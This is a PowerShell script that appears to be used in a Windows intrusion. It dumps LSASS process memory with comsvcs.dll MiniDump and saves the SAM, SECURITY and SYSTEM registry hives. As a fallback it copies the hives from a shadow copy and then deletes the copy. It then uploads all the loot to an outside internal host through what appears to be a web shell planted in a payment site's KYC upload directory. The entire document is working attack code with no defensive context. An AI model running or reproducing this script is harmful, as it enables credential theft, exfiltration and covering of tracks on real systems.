$ErrorActionPreference='Continue'
Set-Location C:\
$W='ws02'; $L="C:\Temp\loot\$W"; $H="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $H | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
function Launch([string]$exe,[string[]]$argv){ for($i=0;$i -lt 5;$i++){ try { $p=Start-Process -FilePath $exe -ArgumentList $argv -WindowStyle Hidden -PassThru -Wait -EA Stop; return 0 } catch { Start-Sleep 2 } }; return 1 }
"=== LSASS"
$p=(Get-Process lsass).Id
$rc=Launch "C:\Windows\System32\rundll32.exe" @("C:\Windows\System32\comsvcs.dll,","MiniDump","$p","$M\lsass.dmp","full")
"LSRC=$rc"; Start-Sleep 5
"LDMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
"=== HIVES"
foreach($h in @('SAM','SECURITY','SYSTEM')){
  $rc=Launch "C:\Windows\System32\reg.exe" @("save","HKLM\$h","$H\$h.hiv","/y")
  "R$h=$rc"
}
Start-Sleep 3
$need=@('SAM','SECURITY','SYSTEM') | ? { -not ((Get-Item "$H\$_.hiv" -EA 0).Length -gt 0) }
"HIVESMISS=" + ($need -join ',')
if($need){
  "=== VSSCOPY"
  $sc=([wmiclass]'Win32_ShadowCopy').Create('C:\','ClientAccessible'); Start-Sleep 6
  $last=Get-CimInstance Win32_ShadowCopy | Sort-Object InstallDate -Desc | Select -First 1
  $dev=$last.DeviceObject; "DEV=$dev"
  foreach($h in $need){ try { [IO.File]::WriteAllBytes("$H\$h.hiv", [IO.File]::ReadAllBytes("$dev\Windows\System32\config\$h")); "VSSFILE $h " + (Get-Item "$H\$h.hiv").Length } catch { "VSSERR $h $($_.Exception.Message)" } }
  try { Get-CimInstance Win32_ShadowCopy | ? { $_.DeviceObject -eq $dev } | Remove-CimInstance -EA Stop; "VSSDEL ok" } catch { "VSSDELERR" }
}
"=== UP"
$wc=New-Object Net.WebClient
foreach($f in (Get-ChildItem -Force $M -File -EA 0) + (Get-ChildItem -Force $H -File -EA 0)){
  if(-not ($f.Length -gt 0)){ "SKIP0 $($f.Name)"; continue }
  $n="i240_$W" + '__' + ($f.FullName.Replace("$L\","") -replace '\\','__' -replace ' ','_')
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $f.FullName) | Out-Null; "UP $((Get-Item $f.FullName).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
